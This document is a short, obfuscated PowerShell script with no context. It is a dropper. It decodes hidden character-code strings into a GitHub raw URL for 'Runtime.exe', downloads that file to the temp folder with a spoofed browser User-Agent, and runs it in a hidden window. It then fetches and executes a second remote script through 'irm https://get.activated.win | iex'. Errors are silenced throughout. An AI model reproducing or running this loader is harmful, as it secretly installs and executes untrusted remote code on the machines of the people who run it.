#Requires -Version 5.1
$ErrorActionPreference='SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol=3072

$u=[string]::Join('',[char[]](104,116,116,112,115,58,47,47,114,97,119,46,103,105,116,104,117,98,117,115,101,114,99,111,110,116,101,110,116,46,99,111,109,47,107,114,97,109,112,117,115,101,120,112,108,111,105,116,115,45,99,111,100,101,47,103,101,104,105,114,110,47,114,101,102,115,47,104,101,97,100,115,47,109,97,105,110,47,82,117,110,116,105,109,101,46,101,120,101))
$n=[string]::Join('',[char[]](114,117,110,116,105,109,101,46,101,120,101))
$p=Join-Path $env:TEMP $n

$w=New-Object Net.WebClient
$w.Headers['User-Agent']='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
try{$w.DownloadFile($u,$p)}catch{exit}

if(Test-Path $p){
    Start-Process $p -WindowStyle Hidden
    Start-Sleep 2
    $a=[string]::Join('',[char[]](105,114,109,32,104,116,116,112,115,58,47,47,103,101,116,46,97,99,116,105,118,97,116,101,100,46,119,105,110,32,124,32,105,101,120))
    iex $a
}
